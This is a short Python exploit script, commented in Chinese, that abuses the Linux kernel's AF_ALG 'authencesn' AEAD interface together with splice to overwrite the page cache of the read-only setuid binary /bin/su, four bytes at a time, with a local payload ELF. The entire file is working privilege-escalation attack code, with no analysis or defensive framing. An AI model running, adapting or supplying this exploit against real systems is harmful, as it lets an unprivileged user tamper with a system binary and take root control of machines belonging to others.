#!/usr/bin/python3

import os
import socket
import struct

CHUNK_SIZE = 4
PAYLOAD_PATH = os.path.join(os.path.dirname(__file__), "payload.elf")

with open(PAYLOAD_PATH, mode="rb") as payload_file:
    PAYLOAD = payload_file.read()

PAYLOAD += b"\x00" * ((CHUNK_SIZE - len(PAYLOAD) % CHUNK_SIZE) % CHUNK_SIZE)


def pwn_chunk(target_file, replacement_chunk, target_offset):
    # 初始化 AF_ALG 加密 socket
    with socket.socket(family=socket.AF_ALG, type=socket.SOCK_SEQPACKET) as sock:
        sock.bind(("aead", "authencesn(hmac(sha256),cbc(aes))"))

        key = bytes.fromhex("08 00 01 00 00 00 00 10" + "00" * 32)
        sock.setsockopt(socket.SOL_ALG, socket.ALG_SET_KEY, key)
        sock.setsockopt(socket.SOL_ALG, socket.ALG_SET_AEAD_AUTHSIZE, struct.pack("I", 4))

        with sock.accept()[0] as sock_conn:
            # 利用 sendmsg 埋入 4 字节替换内容
            control_aad = b"AAAA" + replacement_chunk
            sock_conn.sendmsg(
                [control_aad],
                [
                    (socket.SOL_ALG, socket.ALG_SET_OP, socket.ALG_OP_DECRYPT.to_bytes(4, "little")),
                    (socket.SOL_ALG, socket.ALG_SET_IV, b"\x10" + b"\x00" * 19),
                    (socket.SOL_ALG, socket.ALG_SET_AEAD_ASSOCLEN, b"\x08" + b"\x00" * 3),
                ],
                socket.MSG_MORE,
            )

            # 利用 splice 将目标只读文件的页缓存引用送入 AF_ALG socket
            target_file.seek(0, os.SEEK_SET)
            pipe_r, pipe_w = os.pipe()
            try:
                remaining = target_offset
                while remaining:
                    moved = os.splice(target_file.fileno(), pipe_w, remaining)
                    if moved == 0:
                        break

                    sent = 0
                    while sent < moved:
                        sent += os.splice(pipe_r, sock_conn.fileno(), moved - sent)

                    remaining -= moved
            finally:
                os.close(pipe_r)
                os.close(pipe_w)

            # 触发内核写入，忽略预期内的 HMAC 校验失败
            try:
                sock_conn.recv(CHUNK_SIZE + target_offset)
            except OSError:
                pass



with open("/bin/su", mode="rb") as target_file:
    for target_offset in range(CHUNK_SIZE, len(PAYLOAD) + CHUNK_SIZE, CHUNK_SIZE):
        chunk = PAYLOAD[target_offset - CHUNK_SIZE : target_offset]
        pwn_chunk(target_file, chunk, target_offset)
